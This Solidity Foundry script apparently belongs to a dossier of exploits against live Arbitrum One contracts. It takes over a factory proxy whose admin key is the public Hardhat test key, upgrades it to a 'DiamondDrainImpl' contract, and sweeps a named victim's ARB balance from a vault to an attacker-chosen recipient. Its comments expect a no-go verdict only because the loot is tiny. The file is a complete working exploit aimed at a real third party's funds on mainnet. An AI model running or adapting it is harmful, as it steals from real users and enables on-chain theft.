// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {DiamondDrainImpl} from "../src/DiamondDrainImpl.sol";

interface Vm {
    function envUint(string calldata name) external view returns (uint256);
    function envAddress(string calldata name) external view returns (address);
    function addr(uint256 privateKey) external view returns (address);
    function load(address target, bytes32 slot) external view returns (bytes32);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IBalanceVaultV3View {
    function balances(address _token, address _account) external view returns (uint256);
    function userApproveFactories(address _account, address _factory) external view returns (bool);
    function whiteFactories(address _factory, address _token) external view returns (bool);
}

interface ITransparentUpgradeableProxy {
    function upgradeToAndCall(address newImplementation, bytes calldata data) external payable;
}

/// @notice Guarded Foundry broadcast script for EX-82 (Arbitrum One, chain id 42161).
/// @dev Reads PRIVATE_KEY (must be the publicly documented Hardhat account #0 key from Hardhat docs)
///      and RECIPIENT (your own address) from env. Run WITHOUT --broadcast for a dry-run.
///      EXPECTED VERDICT IS NO-GO: immediate extractable value is only ~0.7195 ARB (~$0.074).
///      This script is provided only as the complete guarded package required for every EX dossier.
contract Execute {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant FACTORY = 0x247B33BADbB44633522C00772384038816675B3c;
    address constant VAULT   = 0x8610D60f5329B0560c8F0CEb80175F342fe943F3;
    address constant ARB     = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant VICTIM  = 0xA2D35E418814A8b6367c66a5ac2FEc8ea16332b2;
    address constant HARDHAT_ADMIN = 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266;
    bytes32 constant ADMIN_SLOT = 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103;

    function run() external {
        require(block.chainid == 42161, "WRONG_CHAIN_ID_EXPECT_42161");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address recipient = vm.envAddress("RECIPIENT");
        address signer = vm.addr(pk);
        require(signer == HARDHAT_ADMIN, "PRIVATE_KEY_IS_NOT_PUBLIC_HARDHAT_ADMIN");
        require(recipient != address(0), "RECIPIENT_ZERO");

        bytes32 adminWord = vm.load(FACTORY, ADMIN_SLOT);
        require(address(uint160(uint256(adminWord))) == HARDHAT_ADMIN, "PROXY_ADMIN_CHANGED");
        require(
            IBalanceVaultV3View(VAULT).userApproveFactories(VICTIM, FACTORY),
            "VICTIM_NOT_APPROVED"
        );
        require(
            IBalanceVaultV3View(VAULT).whiteFactories(FACTORY, ARB),
            "FACTORY_NOT_WHITE_FOR_ARB"
        );
        uint256 amount = IBalanceVaultV3View(VAULT).balances(ARB, VICTIM);
        require(amount > 0, "VICTIM_BALANCE_ZERO");

        vm.startBroadcast(pk);
        DiamondDrainImpl impl = new DiamondDrainImpl();
        bytes memory data = abi.encodeCall(
            DiamondDrainImpl.drain,
            (VAULT, ARB, VICTIM, amount, recipient)
        );
        ITransparentUpgradeableProxy(FACTORY).upgradeToAndCall(address(impl), data);
        vm.stopBroadcast();
    }
}
